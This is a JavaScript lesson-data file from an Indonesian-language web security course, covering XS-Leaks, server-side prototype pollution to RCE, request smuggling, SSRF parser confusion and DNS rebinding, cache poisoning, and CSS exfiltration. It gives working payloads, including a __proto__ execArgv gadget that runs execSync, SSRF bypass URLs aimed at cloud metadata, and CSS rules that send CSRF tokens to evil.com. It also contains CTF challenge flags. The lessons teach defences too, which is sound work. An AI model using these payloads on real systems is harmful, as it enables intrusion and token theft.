export const frontier = [
  {
    id: 'fr-xsleaks',
    group: 'Frontier / Riset Terdepan',
    icon: '🌀',
    navTitle: 'XS-Leaks',
    title: 'Cross-Site Leaks (XS-Leaks)',
    subtitle: 'Menyimpulkan rahasia lintas-origin tanpa pernah membaca datanya — lewat side channel browser.',
    level: 'frontier',
    blocks: [
      { type: 'p', text: 'XS-Leaks adalah disiplin utuh yang jarang dikuasai. Idenya radikal: **kamu tak perlu membaca respons lintas-origin untuk membocorkan rahasianya.** Same-Origin Policy memblok pembacaan langsung, tapi browser membocorkan sinyal sampingan — waktu, jumlah frame, event error, status cache — yang cukup untuk menyimpulkan *state* korban: "apakah korban admin?", "apakah pencarian nama ini menghasilkan 0 hasil?", "apakah korban punya pesan dari X?". Satu bit sekali, tapi cukup untuk deanonimisasi dan pencurian data bertahap.' },

      { type: 'h', text: 'Prinsip inti: oracle 1-bit' },
      { type: 'p', text: 'Setiap teknik XS-Leak adalah **oracle**: sebuah pertanyaan ya/tidak tentang state korban yang dijawab lewat perbedaan perilaku yang bisa diamati dari origin attacker. Rangkai ribuan pertanyaan ya/tidak → bocorkan data utuh (mis. tebak email korban karakter demi karakter lewat endpoint pencarian).' },

      { type: 'h', text: 'Saluran samping yang dieksploitasi' },
      { type: 'table', headers: ['Channel', 'Sinyal yang bocor', 'Contoh oracle'], rows: [
        ['Timing', 'Waktu respons berbeda', 'Query yang cocok lebih lambat → "ada hasil"'],
        ['Frame counting', '`window.length` sebuah frame', 'Jumlah hasil pencarian di halaman ter-frame'],
        ['Error events', '`onload` vs `onerror`', 'Status 200 vs 302/403 → "punya akses?"'],
        ['Cache probing', 'Resource sudah ter-cache?', 'Korban pernah kunjungi halaman spesifik'],
        ['COOP/COEP/CORP', 'Cross-Origin isolation', 'Deteksi header via `window.opener` null-ing'],
        ['Connection pool', 'Kontensi soket global', 'Timing tanpa bergantung jaringan'],
      ]},

      { type: 'h', text: 'Contoh: oracle status code lewat event' },
      { type: 'code', lang: 'html', code: `<!-- Muat resource lintas-origin sebagai <script>/<img>/<link> -->
<!-- 200 memicu onload, error (403/302/500) memicu onerror -->
<script src="https://target.com/admin/panel"
  onload="report('korban ADMIN')"
  onerror="report('bukan admin')"></script>

<!-- Variasi: <img> untuk endpoint yang balas gambar vs error,
     <link rel=stylesheet> untuk membedakan Content-Type. -->` },

      { type: 'h', text: 'Contoh: frame counting' },
      { type: 'code', lang: 'javascript', code: `// Buka halaman pencarian korban sebagai iframe/popup lintas-origin.
// window.length = jumlah subframe. Jika tiap hasil membuat 1 iframe/ad,
// jumlahnya membocorkan berapa banyak hasil pencarian -> oracle.
const w = window.open('https://target.com/search?q=budi@mail');
setTimeout(() => {
  report(w.length);   // 0 = tak ada hasil, >0 = "budi@mail" ada
  // Iterasi q karakter demi karakter -> bocorkan data privat.
}, 1500);` },

      { type: 'callout', variant: 'warn', text: 'XS-Leaks sangat bergantung versi & perilaku browser, serta header isolasi (COOP/COEP/CORP, `SameSite`, `Cross-Origin-Resource-Policy`). Reproduksi butuh ketelitian: kontrol variabel, ukur banyak sampel, dan buktikan oracle konsisten sebelum melaporkan.' },

      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        '`SameSite=Lax`/`Strict` pada cookie — memutus banyak oracle berbasis kredensial otomatis.',
        'Isolasi: `Cross-Origin-Opener-Policy: same-origin`, `Cross-Origin-Resource-Policy`, `Cross-Origin-Embedder-Policy`.',
        '`X-Frame-Options`/`frame-ancestors` — mematikan oracle berbasis framing.',
        'Buat respons **seragam** (waktu & bentuk) terlepas dari state — hilangkan sinyal.',
        'Fetch Metadata (`Sec-Fetch-*`) untuk menolak permintaan lintas-situs yang tak semestinya.',
      ]},

      { type: 'h', text: 'Latihan — pahami oracle-nya' },
      { type: 'challenge', challenge: {
        kind: 'quiz',
        id: 'ch-fr-xsleak',
        diff: 'frontier',
        title: 'Bagaimana XS-Leak membocorkan data?',
        prompt: 'Endpoint /search?q= memuat 1 iframe iklan per hasil. Bagaimana attacker lintas-origin tahu apakah "q" menghasilkan hasil?',
        options: [
          'Membaca body respons /search lewat fetch dengan credentials',
          'Membuka /search sebagai popup lalu membaca window.length (jumlah subframe) — tanpa membaca body',
          'Mengirim CSRF ke /search',
          'Men-decode JWT korban',
        ],
        answer: 1,
        flag: 'BHA{xsleak_frame_counting_oracle}',
        explain: 'SOP memblok membaca body, tapi TIDAK memblok `window.length`. Jumlah subframe bocor lintas-origin → oracle 1-bit "ada hasil / tidak". Pertahanan: COOP + SameSite + respons seragam.',
      }},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[XS-Leaks Wiki (xsleaks.dev)](https://xsleaks.dev/) — katalog lengkap teknik & pertahanan.',
        '[Google Security — XS-Leaks](https://security.googleblog.com/) & riset Fetch Metadata.',
        '[PortSwigger Research — timing & cross-site oracles](https://portswigger.net/research)',
      ]},
    ],
  },
  {
    id: 'fr-server-proto',
    group: 'Frontier / Riset Terdepan',
    icon: '🧬',
    navTitle: 'Server-Side Prototype Pollution',
    title: 'Server-Side Prototype Pollution → RCE',
    subtitle: 'Mencemari Object.prototype di Node.js untuk membelokkan logika, memicu SSRF, hingga eksekusi kode.',
    level: 'frontier',
    blocks: [
      { type: 'p', text: 'Kita sudah bahas prototype pollution *client-side*. Versi **server-side** (Node.js) jauh lebih berbahaya dan jauh lebih sulit dideteksi — bisa berujung **RCE**. Terjadi saat aplikasi menggabungkan input JSON attacker ke sebuah objek secara rekursif (`merge`, `clone`, `defaultsDeep`) tanpa memblok kunci `__proto__`/`constructor`. Karena semua objek mewarisi dari `Object.prototype`, mencemarinya = mengubah perilaku **seluruh aplikasi**.' },

      { type: 'h', text: 'Mekanisme' },
      { type: 'code', lang: 'javascript', code: `// Kode rentan (pola sangat umum di library merge/config):
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object')
      merge(target[key] = target[key] || {}, source[key]);
    else target[key] = source[key];
  }
}
merge({}, JSON.parse(req.body));   // req.body dikontrol attacker

// Payload:
{"__proto__": {"isAdmin": true}}
// Sesudahnya, objek KOSONG mana pun mewarisi isAdmin:
({}).isAdmin   // -> true  (seluruh app terpengaruh)` },

      { type: 'h', text: 'Deteksi black-box (tanpa source)' },
      { type: 'p', text: 'Riset PortSwigger (Gareth Heyes) menunjukkan cara mendeteksinya tanpa melihat kode: cemari properti yang **memantul di respons**. Contoh paling terkenal — mencemari `status`/`json spaces` mengubah bentuk respons server.' },
      { type: 'code', lang: 'text', code: `# Kirim di JSON body, lalu amati perubahan GLOBAL pada respons berikutnya:
{"__proto__": {"json spaces": 10}}   # respons JSON tiba-tiba ter-indentasi lebar!
{"__proto__": {"status": 510}}       # kode status berubah -> konfirmasi pollution
{"__proto__": {"exposedHeaders": ["x"]}}  # header CORS berubah

# Perubahan yang muncul di respons LAIN = bukti prototype tercemar global.` },

      { type: 'h', text: 'Eskalasi ke RCE' },
      { type: 'p', text: 'Bila kamu bisa mencemari prototype DAN aplikasi kemudian men-spawn proses anak, gadget seperti `execArgv`, `shell`, `NODE_OPTIONS`, atau `main` bisa menyuntikkan argumen ke Node/child_process → eksekusi kode.' },
      { type: 'code', lang: 'text', code: `# Contoh gadget child_process (bila app memanggil fork/spawn):
{"__proto__": {"argv0": "node", "shell": "/proc/self/exe",
  "NODE_OPTIONS": "--require /proc/self/environ"}}

# Atau via execArgv untuk menyuntik --eval:
{"__proto__": {"execArgv": ["--eval=require('child_process').execSync('id')"]}}

# Buktikan minimal (mis. bocorkan output 'id' via OOB), jangan destruktif.` },
      { type: 'callout', variant: 'danger', text: 'Mencemari prototype memengaruhi SELURUH proses server, bukan hanya sesimu — bisa mengganggu pengguna lain atau membuat app tak stabil. Uji dengan sangat hati-hati, sebisa mungkin di instans/akun uji, dan pilih gadget non-destruktif untuk PoC.' },

      { type: 'h', text: 'Latihan — cemari prototype' },
      { type: 'challenge', challenge: {
        kind: 'protopollution',
        id: 'ch-fr-proto',
        diff: 'frontier',
        title: 'Suntik gadget lewat __proto__',
        prompt: 'Server menggabungkan JSON-mu secara rekursif. Cemari Object.prototype agar setiap objek mewarisi properti pilihanmu.',
        hint: 'Kirim: {"__proto__": {"isAdmin": true}}  — atau gadget RCE: {"__proto__": {"execArgv": ["--eval=..."]}}',
        flag: 'BHA{server_side_proto_pollution_rce}',
        explain: 'Kunci __proto__ menulis ke Object.prototype, diwariskan ke semua objek. Perbaikan: tolak kunci __proto__/constructor, pakai Map atau Object.create(null), bekukan Object.prototype.',
      }},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[PortSwigger — Server-side prototype pollution](https://portswigger.net/research/server-side-prototype-pollution)',
        '[PortSwigger — Prototype pollution (Web Security Academy)](https://portswigger.net/web-security/prototype-pollution)',
        '[Michał Bentkowski — riset prototype pollution](https://research.securitum.com/)',
      ]},
    ],
  },
  {
    id: 'fr-smuggling-frontier',
    group: 'Frontier / Riset Terdepan',
    icon: '💥',
    navTitle: 'Smuggling Frontier',
    title: 'Request Smuggling: Kelas Terbaru',
    subtitle: 'CL.0, 0.CL, client-side desync, H2C, dan pause-based — titik terdepan riset desync.',
    level: 'frontier',
    blocks: [
      { type: 'p', text: 'Modul Expert & Dewa mengajarkan CL.TE/TE.CL dan HTTP/2 desync. Modul ini membawamu ke **titik paling depan** (riset 2022–2024): kelas desync yang bahkan tim keamanan besar belum tuntas tangani. Di sinilah bug "critical" masih berjatuhan.' },

      { type: 'h', text: 'CL.0 & 0.CL desync' },
      { type: 'p', text: 'Varian di mana salah satu server memperlakukan `Content-Length` seolah **nol** (mengabaikannya untuk endpoint tertentu — mis. redirect statis, error page). Body yang kamu kirim "tertinggal" dan menempel ke request berikutnya. Karena tak butuh `Transfer-Encoding`, ia menembus banyak mitigasi TE klasik.' },
      { type: 'code', lang: 'text', code: `# CL.0 — front-end pakai Content-Length, back-end (utk path ini) abaikan (=0).
POST /static/error-page HTTP/1.1
Host: target.com
Content-Length: 34

GET /admin HTTP/1.1
Host: target.com

# "GET /admin" menempel ke awal request korban berikutnya di koneksi itu.
# Kunci: cari endpoint yang back-end-nya mengabaikan body (redirect/404 statis).` },

      { type: 'h', text: 'Client-Side Desync (browser-powered)' },
      { type: 'p', text: 'Terobosan James Kettle: memicu desync **langsung dari browser korban** tanpa akses ke koneksi back-end. Browser korban mengirim request yang "beracun", meracuni koneksi mereka sendiri — memungkinkan serangan yang sebelumnya butuh posisi man-in-the-middle. Mengubah smuggling dari "server-to-server" menjadi serangan terhadap **pengguna**.' },

      { type: 'h', text: 'H2C Smuggling (HTTP/2 cleartext upgrade)' },
      { type: 'p', text: 'Bila proxy meneruskan header `Upgrade: h2c` ke back-end, attacker bisa "menaikkan" koneksi ke HTTP/2 cleartext dan **menembus (tunnel) melewati kontrol proxy** — mengakses endpoint internal yang diblok di edge (mis. `/admin`, header internal).' },
      { type: 'code', lang: 'text', code: `# Minta upgrade ke h2c; jika proxy meneruskannya, tunnel terbentuk:
GET / HTTP/1.1
Host: target.com
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAoAAAAAIAAAAA

# Lalu kirim frame HTTP/2 langsung ke back-end, lewati aturan proxy.` },

      { type: 'h', text: 'Pause-based & 0.CL desync (2025)' },
      { type: 'p', text: 'Riset "HTTP/1.1 must die: the desync endgame" (James Kettle, Black Hat USA 2025) memperkenalkan **0.CL desync** dan **pause-based / expect-based desync**: mengeksploitasi bagaimana server bereaksi terhadap **jeda** di tengah pengiriman request. Timing pengiriman byte menjadi bagian dari eksploit, membuka desync pada server yang tampak "aman" secara parsing.' },

      { type: 'callout', variant: 'danger', text: 'Semua kelas ini bisa meracuni trafik pengguna nyata atau menyerang mereka langsung. Deteksi WAJIB memakai teknik timing non-destruktif dulu (HTTP Request Smuggler), PoC harus dibatasi ke requestmu sendiri, dan patuhi aturan program dengan ketat.' },

      { type: 'h', text: 'Latihan — pahami CL.0' },
      { type: 'challenge', challenge: {
        kind: 'quiz',
        id: 'ch-fr-smuggle',
        diff: 'frontier',
        title: 'Kenapa CL.0 berhasil?',
        prompt: 'Pada CL.0 desync, apa syarat kuncinya?',
        options: [
          'Back-end dan front-end sama-sama memakai Transfer-Encoding',
          'Ada endpoint yang back-end-nya MENGABAIKAN body request (memperlakukan Content-Length sebagai 0), sementara front-end tetap membacanya',
          'Server memakai HTTP/3',
          'Cookie tidak punya flag Secure',
        ],
        answer: 1,
        flag: 'BHA{cl0_backend_ignores_body}',
        explain: 'CL.0 muncul saat back-end mengabaikan body pada endpoint tertentu (redirect/error statis) padahal front-end memakai Content-Length. Body "tertinggal" mencemari request korban berikutnya di koneksi yang sama.',
      }},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[James Kettle — Browser-Powered Desync Attacks (client-side desync, CL.0)](https://portswigger.net/research/browser-powered-desync-attacks)',
        '[James Kettle — HTTP/1.1 must die: the desync endgame (2025)](https://portswigger.net/research/http1-must-die)',
        '[Bishop Fox — H2C Smuggling](https://bishopfox.com/blog/h2c-smuggling-request)',
        '[HTTP Request Smuggler (extension)](https://github.com/PortSwigger/http-request-smuggler)',
      ]},
    ],
  },
  {
    id: 'fr-url-parser',
    group: 'Frontier / Riset Terdepan',
    icon: '🔗',
    navTitle: 'URL Parser Confusion & DNS Rebinding',
    title: 'SSRF Frontier: Parser Confusion & DNS Rebinding',
    subtitle: 'Dua teknik yang menembus validasi SSRF "yang katanya sudah benar".',
    level: 'frontier',
    blocks: [
      { type: 'p', text: 'Kebanyakan hunter menghapal payload bypass SSRF. Peneliti memahami **kenapa** payload itu bekerja: dua komponen mem-parse URL yang sama secara berbeda. Riset fondasional Orange Tsai ("A New Era of SSRF — Exploiting URL Parsers") menunjukkan bahwa ketidaksepakatan parser adalah sumber bypass tak berujung.' },

      { type: 'h', text: 'URL Parser Confusion' },
      { type: 'p', text: 'Validator memakai satu library untuk mengecek host ("apakah ini domain kami?"), tapi HTTP client memakai library lain untuk benar-benar mengambilnya. Bila keduanya menafsirkan komponen URL (userinfo `@`, fragment `#`, backslash, kurung siku IPv6) berbeda, kamu lolos validasi tapi tetap menjangkau internal.' },
      { type: 'code', lang: 'text', code: `# Allowlist naif: "URL harus mengandung target.com"
http://target.com@169.254.169.254/     # validator lihat host target.com,
                                        # client fetch ke 169.254.169.254
http://169.254.169.254#@target.com/     # fragment mengecoh salah satu parser
http://169.254.169.254/?x=target.com    # target.com hanya di query
http://foo@evil.com\\@target.com/         # backslash: parser berbeda pisah beda
http://target.com\\t.169.254.169.254/     # whitespace/tab confusion
http://[::ffff:169.254.169.254]/         # IPv6-mapped IPv4

# Prinsip: buat komponen 'host' yang dilihat VALIDATOR != yang dipakai CLIENT.` },
      { type: 'callout', variant: 'tip', text: 'Cari tahu library apa yang dipakai target (Java `URL` vs `URI`, Python `urllib` vs `requests`, Node `url` vs `WHATWG URL`, cURL). Tiap pasangan punya perbedaan parsing terdokumentasi — di situlah bypass-mu lahir.' },

      { type: 'h', text: 'DNS Rebinding' },
      { type: 'p', text: 'Bagaimana kalau validasi sudah benar — server me-resolve host, mengecek IP-nya publik, lalu baru fetch? DNS rebinding menyerang **jendela waktu** antara "cek" dan "pakai". Kamu kontrol domain dengan TTL sangat pendek: saat dicek ia menjawab IP publik (lolos), saat di-fetch beberapa detik kemudian ia menjawab `169.254.169.254` (internal).' },
      { type: 'code', lang: 'text', code: `# Domain attacker dengan TTL=0, jawaban berganti-ganti:
#   Query ke-1 (validasi): rebind.evil.com -> 1.2.3.4  (publik, LOLOS cek)
#   Query ke-2 (fetch):     rebind.evil.com -> 169.254.169.254 (internal!)
#
# Attacker cukup arahkan target ke: http://rebind.evil.com/
# Tools: 'singularity' (NCC Group) mengotomasi rebinding.
# Kunci: validasi & penggunaan me-resolve DNS DUA KALI = rentan (TOCTOU).` },
      { type: 'callout', variant: 'info', text: 'Pertahanan sejati: resolve DNS **sekali**, validasi IP hasilnya, lalu fetch ke IP yang sudah divalidasi itu (pin). Jangan resolve ulang. Plus allowlist + blokir rentang internal + IMDSv2.' },

      { type: 'h', text: 'Latihan — bypass allowlist via parser confusion' },
      { type: 'challenge', challenge: {
        kind: 'urlparser',
        id: 'ch-fr-urlparser',
        diff: 'frontier',
        title: 'Tembus validasi "harus mengandung target.local"',
        prompt: 'Validator lolos jika URL mengandung "target.local", tapi HTTP client mem-parse host secara berbeda. Buat client fetch ke 169.254.169.254.',
        hint: 'Gunakan userinfo: http://target.local@169.254.169.254/  — validator lihat "target.local", client fetch ke host setelah @.',
        flag: 'BHA{url_parser_confusion_ssrf}',
        explain: 'Bagian sebelum @ adalah userinfo, bukan host. Validator naif melihat string "target.local"; parser sebenarnya mengambil host setelah @. Perbaikan: parse dengan library yang sama, validasi host hasil parse (bukan string mentah).',
      }},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[Orange Tsai — A New Era of SSRF (URL parser)](https://www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser-In-Trending-Programming-Languages.pdf)',
        '[PortSwigger — SSRF bypasses](https://portswigger.net/web-security/ssrf)',
        '[NCC Group — Singularity (DNS rebinding)](https://github.com/nccgroup/singularity)',
      ]},
    ],
  },
  {
    id: 'fr-cache-advanced',
    group: 'Frontier / Riset Terdepan',
    icon: '🧊',
    navTitle: 'Cache Poisoning Lanjutan',
    title: 'Web Cache Poisoning Tingkat Lanjut',
    subtitle: 'Fat GET, parameter cloaking, dan cache key injection — meracuni cache dengan presisi.',
    level: 'frontier',
    blocks: [
      { type: 'p', text: 'Modul Expert memperkenalkan cache poisoning via unkeyed header. Level frontier adalah tentang **mengendalikan cache key** dengan presisi bedah: menyembunyikan payload dari kunci cache sambil tetap memengaruhi respons, lalu memastikan respons beracun tersimpan untuk korban tanpa merusak trafik nyata.' },

      { type: 'h', text: 'Anatomi: keyed vs unkeyed' },
      { type: 'p', text: 'Cache menyimpan respons berdasarkan **cache key** (biasanya method + host + path + query tertentu). Input yang **tidak** masuk key tapi **memengaruhi** respons (unkeyed) adalah senjatamu: payload tak mengubah key (jadi tersimpan di URL "normal" yang dikunjungi korban) tapi meracuni isinya.' },

      { type: 'h', text: 'Teknik frontier' },
      { type: 'table', headers: ['Teknik', 'Cara kerja'], rows: [
        ['Unkeyed header', '`X-Forwarded-Host`/`-Scheme` memantul ke `<script src>`/redirect'],
        ['Fat GET', 'GET dengan body — sebagian cache abaikan body di key, back-end memakainya'],
        ['Parameter cloaking', 'Selipkan param via `;` atau duplikat agar cache & app pisah beda'],
        ['Cache key injection', 'Karakter normalisasi (`#`, encoding) mengubah key vs path nyata'],
        ['Unkeyed port/method', 'Port/method yang diabaikan key tapi mengubah respons'],
      ]},
      { type: 'code', lang: 'text', code: `# Parameter cloaking — cache key mengambil param berbeda dari app:
GET /?utm=1;callback=alert(1) HTTP/1.1     # cache lihat 'utm', app parse 'callback'

# Fat GET — cache abaikan body, back-end pakai untuk override param:
GET /?param=safe HTTP/1.1
Content-Length: 18

param=payload_xss

# Selalu uji dengan cache-buster unik (?cb=RANDOM) agar tak meracuni
# pengguna nyata saat riset. Param Miner mengotomasi pencarian unkeyed input.` },
      { type: 'callout', variant: 'warn', text: 'Cache poisoning meracuni respons untuk SEMUA pengguna yang berbagi cache key. Saat riset, selalu tambahkan cache-buster unik agar payloadmu tersimpan di key yang hanya kamu akses. Baru buktikan dampak "tanpa buster" secara hati-hati saat menulis PoC.' },

      { type: 'h', text: 'Latihan — racuni cache lewat unkeyed header' },
      { type: 'challenge', challenge: {
        kind: 'cachepoison',
        id: 'ch-fr-cache',
        diff: 'frontier',
        title: 'Suntik script lewat X-Forwarded-Host',
        prompt: 'Header X-Forwarded-Host tidak masuk cache key tapi dipantulkan ke <script src>. Racuni respons yang di-cache.',
        hint: 'Set X-Forwarded-Host ke domain yang kamu kontrol, mis. evil.com',
        flag: 'BHA{web_cache_poisoning_xss}',
        explain: 'Header unkeyed yang memantul ke src script membuat kamu mengendalikan JS yang disajikan cache ke semua pengunjung. Perbaikan: jangan pantulkan header host tak tepercaya; masukkan semua input yang memengaruhi respons ke cache key.',
      }},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[James Kettle — Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)',
        '[James Kettle — Web Cache Entanglement](https://portswigger.net/research/web-cache-entanglement)',
        '[PortSwigger — Web cache poisoning (Academy)](https://portswigger.net/web-security/web-cache-poisoning)',
      ]},
    ],
  },
  {
    id: 'fr-no-js',
    group: 'Frontier / Riset Terdepan',
    icon: '🎨',
    navTitle: 'Serangan Tanpa JS',
    title: 'Serangan Tanpa JavaScript: CSS Injection & Cookie Attacks',
    subtitle: 'Mencuri data saat CSP mematikan semua script — dan menyalahgunakan mekanika cookie.',
    level: 'frontier',
    blocks: [
      { type: 'p', text: 'CSP ketat mematikan XSS "biasa". Peneliti kelas dunia tetap mengeksfiltrasi data **tanpa satu baris JavaScript pun**, dan menyalahgunakan kuirk cookie yang diabaikan hampir semua orang. Dua area ini membedakan yang menyerah di depan CSP dari yang menembusnya.' },

      { type: 'h', text: 'CSS Injection — eksfiltrasi tanpa script' },
      { type: 'p', text: 'Bila kamu bisa menyuntik **CSS** (bukan JS) ke halaman — via tema, markdown, atau sanitizer yang mengizinkan `<style>` — kamu bisa mencuri data rahasia (token CSRF, nilai input) memakai **attribute selector** yang memicu request gambar hanya jika nilai cocok. Bocor karakter demi karakter, menembus CSP `script-src`.' },
      { type: 'code', lang: 'css', code: `/* Target: <input name="csrf" value="s3cr3t"> */
/* Selector cocok jika value DIMULAI dengan 's', lalu memuat url -> bocor 1 char */
input[name="csrf"][value^="a"]{background:url(https://evil.com/leak?c=a)}
input[name="csrf"][value^="b"]{background:url(https://evil.com/leak?c=b)}
/* ...255 aturan untuk semua karakter. Yang cocok memicu request. */

/* Bocorkan karakter berikutnya dengan value^="sa", "sb", ... (iteratif). */
/* @import berantai memungkinkan eksfiltrasi berurutan otomatis. */
@import url(https://evil.com/next-stage.css);` },
      { type: 'callout', variant: 'tip', text: 'CSS injection sering diremehkan karena "cuma CSS". Padahal ia menembus CSP yang memblok script, dan mencuri token anti-CSRF/2FA. Vektor umum: fitur tema kustom, editor markdown, email HTML, dan sanitizer yang mempertahankan `style`.' },

      { type: 'h', text: 'Cookie Attacks (kuirk yang diabaikan)' },
      { type: 'p', text: 'Cookie punya mekanika aneh yang jadi sumber bug: mereka dibagi antar-subdomain, tidak terisolasi port, dan parser-nya penuh edge case. Serangan yang jarang diuji:' },
      { type: 'list', items: [
        '**Cookie Tossing**: subdomain (mis. yang kamu kuasai lewat takeover/XSS) menyetel cookie untuk domain induk → menimpa/memaksa nilai di aplikasi utama.',
        '**Session Fixation**: paksa korban memakai session ID yang kamu tahu (via cookie tossing/URL), lalu ambil alih setelah korban login.',
        '**Bypass prefix `__Host-`/`__Secure-`**: prefix ini menjanjikan integritas, tapi parsing quirk atau cookie tanpa prefix dari subdomain bisa mengecoh aplikasi yang memercayai nama saja.',
        '**Cookie Bomb (DoS)**: setel banyak cookie besar di subdomain → request korban ke domain induk melampaui batas header → 400/431, memblok akses korban.',
        '**Cookie Sandwiching / parsing confusion**: karakter khusus (`;`, `=`, quote) membuat server salah baca batas cookie → menyelundupkan/menimpa nilai.',
      ]},
      { type: 'callout', variant: 'danger', text: 'Cookie tossing & fixation menyerang pengguna nyata dan sering butuh kontrol subdomain (mis. hasil subdomain takeover). Buktikan pada akun ujimu, dan laporkan chain-nya (takeover → cookie tossing → ATO) sebagai satu kesatuan bernilai tinggi.' },

      { type: 'h', text: 'Latihan — curi token via CSS' },
      { type: 'challenge', challenge: {
        kind: 'cssinjection',
        id: 'ch-fr-css',
        diff: 'frontier',
        title: 'Eksfiltrasi tanpa JavaScript',
        prompt: 'CSP memblok semua script. Susun CSS yang mencuri nilai <input name="csrf"> ke server-mu.',
        hint: 'Gabungkan attribute selector dengan url(): input[name="csrf"][value^="a"]{background:url(https://evil.com/a)}',
        flag: 'BHA{css_exfiltration_no_js}',
        explain: 'Attribute selector (^=, *=, $=) mencocokkan isi value; background:url() memicu request HTTP hanya jika cocok → oracle 1-char, tanpa JS, menembus script-src CSP. Perbaikan: sanitasi/blok CSS pihak-ketiga, jangan izinkan <style>/style dari pengguna.',
      }},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[PortSwigger — CSS injection & data exfiltration](https://portswigger.net/research)',
        '[Cure53 — CSS-based attacks](https://cure53.de/)',
        '[HackTricks — Cookie Tossing / Bomb / Fixation](https://book.hacktricks.wiki/)',
        '[MDN — Cookie prefixes __Host-/__Secure-](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies)',
      ]},
    ],
  },
]
